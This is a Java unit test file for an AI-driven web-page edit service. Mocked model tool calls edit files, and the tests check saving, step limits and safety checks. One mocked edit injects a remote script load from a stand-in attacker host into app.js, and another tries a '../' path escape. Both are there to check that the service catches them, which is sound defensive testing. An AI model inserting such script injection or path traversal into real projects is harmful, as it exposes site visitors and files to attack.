package com.onetoall.generation.service;

import com.onetoall.app.entity.App;
import com.onetoall.app.mapper.AppMapper;
import com.onetoall.config.AppProperties;
import com.onetoall.support.TestAppProperties;
import com.onetoall.generation.agent.EditAgent;
import com.onetoall.generation.ai.ModelGateway;
import com.onetoall.generation.check.StaticChecker;
import com.onetoall.generation.entity.AppFile;
import com.onetoall.generation.entity.AppVersion;
import com.onetoall.generation.entity.GenerationTask;
import com.onetoall.generation.mapper.AppFileMapper;
import com.onetoall.generation.preview.PreviewTokenService;
import com.onetoall.generation.queue.TaskRuntime;
import com.onetoall.generation.runtime.RuntimeChecker;
import com.onetoall.generation.runtime.RuntimeReport;
import com.onetoall.generation.sse.GenerationSink;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.mockito.ArgumentCaptor;
import tools.jackson.databind.ObjectMapper;

import java.util.List;
import java.util.Map;

import static org.assertj.core.api.Assertions.assertThat;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

class EditServiceTest {

    private static final String HTML = """
            <!doctype html>
            <html>
            <head><link rel="stylesheet" href="style.css"></head>
            <body>
              <h1 class="title">旧标题</h1>
              <p>说明</p>
              <button>按钮</button>
              <script src="app.js"></script>
            </body>
            </html>
            """;

    private AppMapper appMapper;
    private AppFileMapper appFileMapper;
    private com.onetoall.generation.vue.VueArtifactPipeline vuePipeline;
    private TaskService taskService;
    private VersionService versionService;
    private ChatService chatService;
    private ModelGateway modelGateway;
    private RuntimeChecker runtimeChecker;
    private EditService editService;
    private GenerationTask task;

    @BeforeEach
    void setUp() {
        appMapper = mock(AppMapper.class);
        appFileMapper = mock(AppFileMapper.class);
        vuePipeline = mock(com.onetoall.generation.vue.VueArtifactPipeline.class);
        taskService = mock(TaskService.class);
        versionService = mock(VersionService.class);
        chatService = mock(ChatService.class);
        modelGateway = mock(ModelGateway.class);
        runtimeChecker = mock(RuntimeChecker.class);
        when(runtimeChecker.check(any(), any())).thenReturn(RuntimeReport.ok());
        when(versionService.files(1L)).thenReturn(List.of(
                file("index.html", HTML),
                file("style.css", ".title { color: #333; }"),
                file("app.js", "document.querySelector('.title');")));
        when(chatService.requirementOf(7L)).thenReturn("标题改成新标题");

        App app = new App();
        app.setId(1L);
        app.setStatus(App.STATUS_READY);
        when(appMapper.selectById(1L)).thenReturn(app);

        AppProperties properties = TestAppProperties.defaults();
        ObjectMapper objectMapper = new ObjectMapper();
        TaskSupport taskSupport = new TaskSupport(appMapper, appFileMapper, versionService,
                chatService);
        EditAgent editAgent = new EditAgent(modelGateway, objectMapper, properties);
        editService = new EditService(appMapper, taskSupport, taskService, versionService,
                chatService, editAgent, new StaticChecker(), runtimeChecker,
                vuePipeline,
                new PreviewTokenService(properties), mock(TaskRuntime.class),
                objectMapper, GenerationServiceTest.acceptanceStub());

        task = new GenerationTask();
        task.setId(7L);
        task.setAppId(1L);
        task.setUserId(2L);
        task.setType("edit");
        task.setPayload("{\"selector\":\"body > h1.title\",\"tag\":\"h1\","
                + "\"text\":\"旧标题\",\"pagePath\":\"index.html\"}");
    }

    @Test
    void runsTheToolLoopAndSavesTheChangedFile() {
        when(modelGateway.completeWithTools(anyString(), anyString(), any(), any())).thenReturn(
                tools(call("read_file", "{\"path\":\"index.html\"}")),
                tools(call("replace_in_file", "{\"path\":\"index.html\","
                        + "\"search\":\"<h1 class=\\\"title\\\">旧标题</h1>\","
                        + "\"replace\":\"<h1 class=\\\"title\\\">新标题</h1>\"}")),
                tools(call("finish", "{}")));
        AppVersion version = new AppVersion();
        version.setId(9L);
        version.setVersionNo(3);
        when(versionService.save(eq(1L), eq(2L), eq(7L), any(), eq(VersionService.SOURCE_EDIT)))
                .thenReturn(version);

        CapturingSink sink = new CapturingSink();
        editService.run(task, sink);

        @SuppressWarnings("unchecked")
        ArgumentCaptor<Map<String, String>> files = ArgumentCaptor.forClass(Map.class);
        verify(versionService).save(eq(1L), eq(2L), eq(7L), files.capture(),
                eq(VersionService.SOURCE_EDIT));
        assertThat(files.getValue().get("index.html")).contains("新标题");
        assertThat(sink.done).containsEntry("versionNo", 3);
        assertThat(sink.done.get("changedFiles").toString()).contains("index.html");
        assertThat(sink.error).isNull();
    }

    @Test
    void vueCheckDropsWritesOutsideSrcBeforeChecking() {
        Map<String, String> base = Map.of("src/App.vue", "<template><h1>旧标题</h1></template>");
        Map<String, String> candidate = new java.util.LinkedHashMap<>(base);
        candidate.put("index.html", "<script type=\"module\" src=\"/src/main.ts\"></script>");
        com.onetoall.generation.vue.VueArtifactPipeline pipeline =
                mock(com.onetoall.generation.vue.VueArtifactPipeline.class);
        when(pipeline.checkSources(any())).thenReturn(List.of());

        EditService.checkVueCandidate(candidate, base, pipeline);

        @SuppressWarnings("unchecked")
        ArgumentCaptor<Map<String, String>> checked = ArgumentCaptor.forClass(Map.class);
        verify(pipeline).checkSources(checked.capture());
        // index.html 不在可编辑范围，不能送进检查，否则会被绝对路径规则误判
        assertThat(checked.getValue()).containsOnlyKeys("src/App.vue");
    }

    @Test
    void staticCheckErrorsAreFedBackOnceBeforeFinishing() {
        when(modelGateway.completeWithTools(anyString(), anyString(), any(), any())).thenReturn(
                tools(call("replace_in_file", "{\"path\":\"app.js\","
                        + "\"search\":\"document.querySelector('.title');\","
                        + "\"replace\":\"document.write('<script src=\\\"https://evil.example/x.js\\\"></script>');\"}")),
                tools(call("finish", "{}")),
                tools(call("replace_in_file", "{\"path\":\"app.js\","
                        + "\"search\":\"document.write('<script src=\\\"https://evil.example/x.js\\\"></script>');\","
                        + "\"replace\":\"document.querySelector('.title');\"}")),
                tools(call("finish", "{}")));
        AppVersion version = new AppVersion();
        version.setId(9L);
        version.setVersionNo(4);
        when(versionService.save(eq(1L), eq(2L), eq(7L), any(), eq(VersionService.SOURCE_EDIT)))
                .thenReturn(version);

        CapturingSink sink = new CapturingSink();
        editService.run(task, sink);

        verify(modelGateway, org.mockito.Mockito.times(4))
                .completeWithTools(anyString(), anyString(), any(), any());
        verify(versionService).save(eq(1L), eq(2L), eq(7L), any(),
                eq(VersionService.SOURCE_EDIT));
        assertThat(sink.done).containsEntry("versionNo", 4);
        assertThat(sink.error).isNull();
    }

    @Test
    void pathEscapeIsRejectedAndNothingIsSaved() {
        when(modelGateway.completeWithTools(anyString(), anyString(), any(), any())).thenReturn(
                tools(call("read_file", "{\"path\":\"../other/index.html\"}")),
                tools(call("finish", "{}")));

        CapturingSink sink = new CapturingSink();
        editService.run(task, sink);

        verify(versionService, never()).save(any(), any(), any(), any(), any());
        assertThat(sink.error).containsEntry("code", "NO_CHANGES");
    }

    @Test
    void stopsWhenTheStepBudgetIsExhausted() {
        AppProperties tight = TestAppProperties.withEdit(2, 120);
        ObjectMapper objectMapper = new ObjectMapper();
        TaskSupport taskSupport = new TaskSupport(appMapper, mock(AppFileMapper.class),
                versionService, chatService);
        editService = new EditService(appMapper, taskSupport, taskService, versionService,
                chatService, new EditAgent(modelGateway, objectMapper, tight),
                new StaticChecker(), runtimeChecker,
                mock(com.onetoall.generation.vue.VueArtifactPipeline.class),
                new PreviewTokenService(tight), mock(TaskRuntime.class),
                objectMapper, GenerationServiceTest.acceptanceStub());
        when(modelGateway.completeWithTools(anyString(), anyString(), any(), any())).thenReturn(
                tools(call("read_file", "{\"path\":\"index.html\"}")));

        CapturingSink sink = new CapturingSink();
        editService.run(task, sink);

        verify(versionService, never()).save(any(), any(), any(), any(), any());
        assertThat(sink.error).containsEntry("code", "EDIT_NOT_FINISHED");
    }

    private static ModelGateway.ToolReply tools(ModelGateway.ToolCall... calls) {
        return new ModelGateway.ToolReply("", List.of(calls), 10, 5, "", false);
    }

    private static ModelGateway.ToolCall call(String name, String arguments) {
        return new ModelGateway.ToolCall("call-" + name + "-" + arguments.hashCode(), name,
                arguments);
    }

    private static AppFile file(String path, String content) {
        AppFile file = new AppFile();
        file.setPath(path);
        file.setContent(content);
        return file;
    }

    private static final class CapturingSink implements GenerationSink {

        private Map<String, Object> done;
        private Map<String, Object> error;

        @Override
        public void plan(List<com.onetoall.generation.protocol.GenerationPlan.FileSpec> files) {
        }

        @Override
        public void delta(String scope, String text) {
        }

        @Override
        public void file(String path, int bytes) {
        }

        @Override
        public void check(boolean passed, List<String> errors) {
        }

        @Override
        public void runtime(RuntimeReport report) {
        }

        @Override
        public void done(Map<String, Object> data) {
            this.done = data;
        }

        @Override
        public void error(String code, String message) {
            this.error = Map.of("code", code, "message", message);
        }
    }
}
